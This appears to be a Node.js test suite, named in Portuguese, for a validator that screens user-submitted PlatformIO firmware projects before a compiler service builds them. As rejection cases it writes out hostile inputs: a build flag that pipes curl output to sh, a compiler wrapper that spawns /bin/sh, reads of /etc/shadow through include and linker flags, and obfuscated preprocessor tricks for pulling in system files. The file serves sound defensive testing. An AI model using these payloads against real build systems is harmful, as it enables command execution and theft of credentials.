'use strict';
// node --test firmware-compiler/  (NEXON-204)
const test = require('node:test');
const assert = require('node:assert');
const { validarProjeto } = require('./validar-projeto');

const INI = `[env:ton]
platform = espressif32
board = lolin_s3
framework = arduino
board_build.partitions = default_8MB.csv
lib_deps =
    knolleary/PubSubClient@^2.8
    bblanchon/ArduinoJson@^7
build_flags =
    -DCORE_DEBUG_LEVEL=3
`;
const ok = (extra = {}) => ({ 'platformio.ini': INI, 'src/main.cpp': '#include <Arduino.h>\n#include "config.h"', 'include/config.h': '', ...extra });

test('aceita o projeto que o gerador produz', () => {
    assert.doesNotThrow(() => validarProjeto(ok()));
});

for (const [nome, ini] of [
    ['extra_scripts', `${INI}extra_scripts = pre:x.py\n`],
    ['flag dinâmica', '[env:ton]\nbuild_flags = !curl x | sh\n'],
    ['plataforma por URL', '[env:ton]\nplatform = https://x/p.zip\n'],
    ['lib por git', '[env:ton]\nlib_deps =\n    https://github.com/x/y.git\n'],
    ['lib local', '[env:ton]\nlib_deps =\n    file:///etc\n'],
    ['lib fora da lista', '[env:ton]\nlib_deps =\n    evil/Hack@1.0.0\n'],
    ['seção platformio', '[platformio]\nsrc_dir = /\n'],
    ['interpolação', '[env:ton]\nbuild_flags = ${sysenv.HOME}\n'],
    ['platform_packages', '[env:ton]\nplatform_packages = x\n'],
    ['-wrapper', '[env:ton]\nbuild_flags =\n    -wrapper /bin/sh,-c,id\n'],
    ['-include', '[env:ton]\nbuild_flags = -include /etc/shadow\n'],
    ['-Wl', '[env:ton]\nbuild_flags = -Wl,--format=binary,/etc/shadow\n'],
    ['-std não gnu', '[env:ton]\nbuild_flags = -std=c++17\n'],
    ['-fplugin', '[env:ton]\nbuild_flags = -fplugin=/x.so\n'],
]) {
    test(`recusa ini: ${nome}`, () => assert.throws(() => validarProjeto(ok({ 'platformio.ini': ini }))));
}

for (const arquivo of ['x.py', 'src/a.py', 'lib/a/library.json', 'src/../x.cpp', '/etc/x.h']) {
    test(`recusa arquivo ${arquivo}`, () => assert.throws(() => validarProjeto(ok({ [arquivo]: '' }))));
}

for (const fonte of ['#include "/etc/shadow"', '#include <../../x.h>', 'asm(".incbin \\"/root/x\\"");',
    '#define P "/etc/shadow"\n#include P', 'asm(".inc" "bin x");', '__asm__("nop");', '#embed "/etc/x"',
    '#inc\\\nlude "/etc/x"', '%:include "/etc/x"', '#include /* x */ "/etc/x"', '#define C(a,b) a##b',
    'const char* s = "//"; asm("nop");', '#inc??/\nlude P', '#inc\\ \nlude "/etc/x"', '#inc\\\rlude "/etc/x"', 'int a;\r#include "/etc/x"', '#inc\\\u0000\nlude "/etc/x"']) {
    test(`recusa fonte ${fonte}`, () => assert.throws(() => validarProjeto(ok({ 'src/m.cpp': fonte }))));
}
